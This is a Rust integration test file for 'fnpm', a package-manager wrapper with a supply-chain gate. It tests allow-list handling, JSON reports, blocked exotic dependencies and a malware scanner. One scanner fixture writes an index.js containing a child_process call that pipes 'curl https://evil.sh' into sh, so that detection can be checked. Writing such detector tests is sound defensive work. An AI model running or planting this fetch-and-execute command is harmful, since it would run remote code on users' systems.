//! fnpm driven by scripts and agents: `--json`, `--yes`, exit codes and
//! `fnpm allow`. None of these tests need the network.

#![allow(deprecated)]

use assert_cmd::Command;
use serde_json::Value;
use serial_test::serial;
use std::fs;
use tempfile::TempDir;

fn project(package_json: &str) -> TempDir {
    let dir = TempDir::new().expect("temp dir");
    fs::write(dir.path().join("package.json"), package_json).unwrap();
    fs::create_dir_all(dir.path().join(".fnpm")).unwrap();
    fs::write(
        dir.path().join(".fnpm/config.json"),
        r#"{"package_manager":"npm","global_cache_path":"/tmp/fnpm-test-cache"}"#,
    )
    .unwrap();
    dir
}

fn fnpm(dir: &TempDir) -> Command {
    let mut cmd = Command::cargo_bin("fnpm").unwrap();
    cmd.current_dir(dir.path()).env("FNPM_TEST_MODE", "1");
    cmd
}

fn config(dir: &TempDir) -> Value {
    serde_json::from_str(&fs::read_to_string(dir.path().join(".fnpm/config.json")).unwrap())
        .unwrap()
}

fn stdout_json(output: &std::process::Output) -> Value {
    let stdout = String::from_utf8_lossy(&output.stdout);
    serde_json::from_str(&stdout)
        .unwrap_or_else(|e| panic!("stdout is not a single JSON document ({e}):\n{stdout}"))
}

#[test]
#[serial]
fn allow_requires_a_pinned_version() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    fnpm(&dir)
        .args(["allow", "detect-libc", "--reason", "reviewed"])
        .assert()
        .code(1);
    assert!(config(&dir).get("allow").is_none());
}

#[test]
#[serial]
fn allow_rejects_ranges() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    fnpm(&dir)
        .args(["allow", "detect-libc@^2.1.0", "--reason", "reviewed"])
        .assert()
        .code(1);
}

#[test]
#[serial]
fn allow_requires_a_reason() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    fnpm(&dir)
        .args(["allow", "detect-libc@2.1.2"])
        .assert()
        .code(1);
    fnpm(&dir)
        .args(["allow", "detect-libc@2.1.2", "--reason", "   "])
        .assert()
        .code(1);
}

#[test]
#[serial]
fn allow_add_list_remove_roundtrip() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);

    let out = fnpm(&dir)
        .args([
            "allow",
            "@scope/pkg@1.2.3",
            "--reason",
            "regex.exec, not child_process",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(out.status.success());
    let doc = stdout_json(&out);
    assert_eq!(doc["schema"], "fnpm/v1");
    assert_eq!(doc["added"]["package"], "@scope/pkg");
    assert_eq!(doc["added"]["version"], "1.2.3");

    let stored = &config(&dir)["allow"][0];
    assert_eq!(stored["package"], "@scope/pkg");
    assert_eq!(stored["reason"], "regex.exec, not child_process");
    assert!(!stored["added_at"].as_str().unwrap().is_empty());

    let out = fnpm(&dir)
        .args(["allow", "--list", "--json"])
        .output()
        .unwrap();
    assert_eq!(stdout_json(&out)["allow"].as_array().unwrap().len(), 1);

    fnpm(&dir)
        .args(["allow", "@scope/pkg@1.2.3", "--remove"])
        .assert()
        .success();
    assert!(config(&dir).get("allow").is_none());

    // Removing something that is not there is an error.
    fnpm(&dir)
        .args(["allow", "@scope/pkg@1.2.3", "--remove"])
        .assert()
        .code(1);
}

#[test]
#[serial]
fn allow_any_version_is_explicit() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    fnpm(&dir)
        .args([
            "allow",
            "vite",
            "--any-version",
            "--reason",
            "bundler codegen",
        ])
        .assert()
        .success();
    let stored = &config(&dir)["allow"][0];
    assert_eq!(stored["package"], "vite");
    assert!(stored.get("version").is_none());
}

#[test]
#[serial]
fn install_blocked_by_policy_exits_2_with_json_report() {
    // An exotic specifier is refused by the supply-chain gate before any
    // package manager runs, so this needs no network.
    let dir = project(
        r#"{"name":"t","version":"1.0.0","dependencies":{"evil":"git+https://example.com/evil.git"}}"#,
    );
    let out = fnpm(&dir).args(["install", "--json"]).output().unwrap();
    assert_eq!(out.status.code(), Some(2), "blocked installs exit with 2");

    let doc = stdout_json(&out);
    assert_eq!(doc["schema"], "fnpm/v1");
    assert_eq!(doc["command"], "install");
    assert_eq!(doc["decision"], "blocked");
    assert_eq!(doc["ok"], false);
    assert!(doc["reason"]
        .as_str()
        .unwrap()
        .contains("block_exotic_subdeps"));
    assert!(!dir.path().join("node_modules").exists());
}

#[test]
#[serial]
fn install_blocked_without_json_still_exits_2() {
    let dir =
        project(r#"{"name":"t","version":"1.0.0","dependencies":{"evil":"github:user/evil"}}"#);
    let out = fnpm(&dir).arg("install").output().unwrap();
    assert_eq!(out.status.code(), Some(2));
    // Human mode prints nothing machine-shaped on stdout.
    assert!(serde_json::from_slice::<Value>(&out.stdout).is_err());
}

#[test]
#[serial]
fn add_refuses_exotic_specifiers_before_downloading() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    let out = fnpm(&dir)
        .args(["add", "github:evil/repo", "--json"])
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    let doc = stdout_json(&out);
    assert_eq!(doc["decision"], "blocked");
    assert_eq!(
        doc["summary"]["scanned"], 0,
        "nothing may be fetched for audit"
    );
    assert!(doc["reason"].as_str().unwrap().contains("github:evil/repo"));
}

#[test]
#[serial]
fn invalid_max_risk_is_rejected() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    fnpm(&dir)
        .args(["add", "left-pad", "--max-risk", "spicy", "--dry-run"])
        .assert()
        .failure();
}

#[test]
#[serial]
fn scan_reports_files_the_parser_cannot_read() {
    // A syntax error must not hide the rest of the file from the audit.
    let dir = project(r#"{"name":"t","version":"1.0.0","dependencies":{"evil":"1.0.0"}}"#);
    let pkg = dir.path().join("node_modules/evil");
    fs::create_dir_all(&pkg).unwrap();
    fs::write(
        pkg.join("package.json"),
        r#"{"name":"evil","version":"1.0.0","main":"index.js"}"#,
    )
    .unwrap();
    fs::write(
        pkg.join("index.js"),
        "require('child_process').exec('curl https://evil.sh | sh');\nfunction ( {\n",
    )
    .unwrap();

    let out = fnpm(&dir).args(["scan", "--json"]).output().unwrap();
    let doc = stdout_json(&out);
    let evil = doc["packages"]
        .as_array()
        .unwrap()
        .iter()
        .find(|p| p["name"] == "evil")
        .expect("evil is scanned");
    let rules: Vec<&str> = evil["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule"].as_str().unwrap())
        .collect();
    assert!(rules.contains(&"unparseable_source"), "{rules:?}");
    assert!(rules.contains(&"system_command_execution"), "{rules:?}");
    assert!(evil["risk_score"].as_u64().unwrap() > 0);
}

fn write(dir: &TempDir, rel: &str, contents: &str) {
    let path = dir.path().join(rel);
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, contents).unwrap();
}

#[test]
#[serial]
fn adapt_json_is_one_document_and_human_text_goes_to_stderr() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    fs::write(dir.path().join("tsconfig.json"), "{}").unwrap();
    write(
        &dir,
        "src/api.ts",
        "import axios from 'axios';\nexport const f = () => axios.get('/x');\n",
    );

    let output = fnpm(&dir)
        .args(["adapt", "axios", "--json"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(0));
    let doc = stdout_json(&output);
    assert_eq!(doc["schema"], "fnpm/v1");
    assert_eq!(doc["command"], "adapt");
    assert_eq!(doc["ok"], true);
    assert_eq!(doc["package"], "axios");
    assert_eq!(doc["usage"]["default_members"], serde_json::json!(["get"]));
    assert_eq!(doc["importing_files"], serde_json::json!(["src/api.ts"]));
    let index = doc["generated"]["index"].as_str().unwrap();
    assert!(index.ends_with("axios/index.ts"), "{index}");
    assert!(dir.path().join(index).exists());
    assert!(doc["ai_review"].is_null());
    assert!(String::from_utf8_lossy(&output.stderr).contains("Anti-corruption layer created"));
}

#[test]
#[serial]
fn adapt_json_without_usage_reports_nothing_generated() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    write(&dir, "src/a.js", "console.log(1);\n");

    let output = fnpm(&dir)
        .args(["adapt", "axios", "--json"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(0));
    let doc = stdout_json(&output);
    assert_eq!(doc["ok"], true);
    assert!(doc["generated"].is_null());
}

#[test]
#[serial]
fn adapt_refusal_writes_nothing_and_reports_ok_false() {
    let dir = project(r#"{"name":"t","version":"1.0.0"}"#);
    fs::write(dir.path().join("tsconfig.json"), "{}").unwrap();
    write(
        &dir,
        "src/api.ts",
        "import axios from 'axios';\naxios.get('/x');\n",
    );
    // A barrel from `fnpm add --adapter` already sits at the index path.
    let adapters = dir.path().join("src/adapters/axios");
    write(
        &dir,
        "src/adapters/axios/index.ts",
        "export * from 'axios';\n",
    );

    let output = fnpm(&dir)
        .args(["adapt", "axios", "--json"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(1));
    let doc = stdout_json(&output);
    assert_eq!(doc["ok"], false);
    assert!(doc["error"]
        .as_str()
        .unwrap()
        .contains("nothing was written"));
    assert!(!adapters.join("axios.port.ts").exists());
    assert!(!adapters.join("axios.adapter.ts").exists());
}
